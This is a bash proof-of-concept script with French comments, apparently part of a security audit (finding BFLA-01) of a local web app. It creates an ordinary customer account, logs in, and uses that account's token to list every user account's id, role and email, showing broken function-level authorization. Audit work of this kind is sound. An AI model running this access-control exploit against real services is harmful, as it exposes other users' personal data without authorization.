#!/usr/bin/env bash
# Fiche BFLA-01 (docs/rapport-audit.md) : une fonction d'administration (lister tous les comptes)
# accessible à un compte client ordinaire, sans aucun rôle particulier.
set -euo pipefail

BASE_URL="${BASE_URL:-http://127.0.0.1:3001}"
STAMP="$(date +%s)"
EMAIL="audit-ordinaire-${STAMP}@local.test"
PASSWORD="Audit-ordinaire-${STAMP}Aa1!"

echo "== Création d'un compte client ordinaire =="
curl -sS -X POST "$BASE_URL/api/Users/" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\",\"passwordRepeat\":\"$PASSWORD\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"n/a\"}" >/dev/null

LOGIN="$(curl -sS -X POST "$BASE_URL/rest/user/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}")"
TOKEN="$(echo "$LOGIN" | python3 -c 'import json,sys; print(json.load(sys.stdin)["authentication"]["token"])')"
echo "Compte créé, rôle attendu : customer."

echo
echo "== PREUVE — ce compte ordinaire liste TOUS les comptes (devrait être 403, réservé à un rôle admin) =="
curl -sS -w '\nHTTP %{http_code}\n' -H "Authorization: Bearer $TOKEN" "$BASE_URL/api/Users/" -o /tmp/bfla-users.json -D /tmp/bfla-users-headers.txt
cat /tmp/bfla-users-headers.txt | head -2
python3 -c "
import json
d = json.load(open('/tmp/bfla-users.json'))
users = d['data']
print(f'{len(users)} comptes renvoyés à un compte sans privilège :')
for u in users:
    print(f\"  id={u['id']:<3} role={u['role']:<9} email={u['email']}\")"
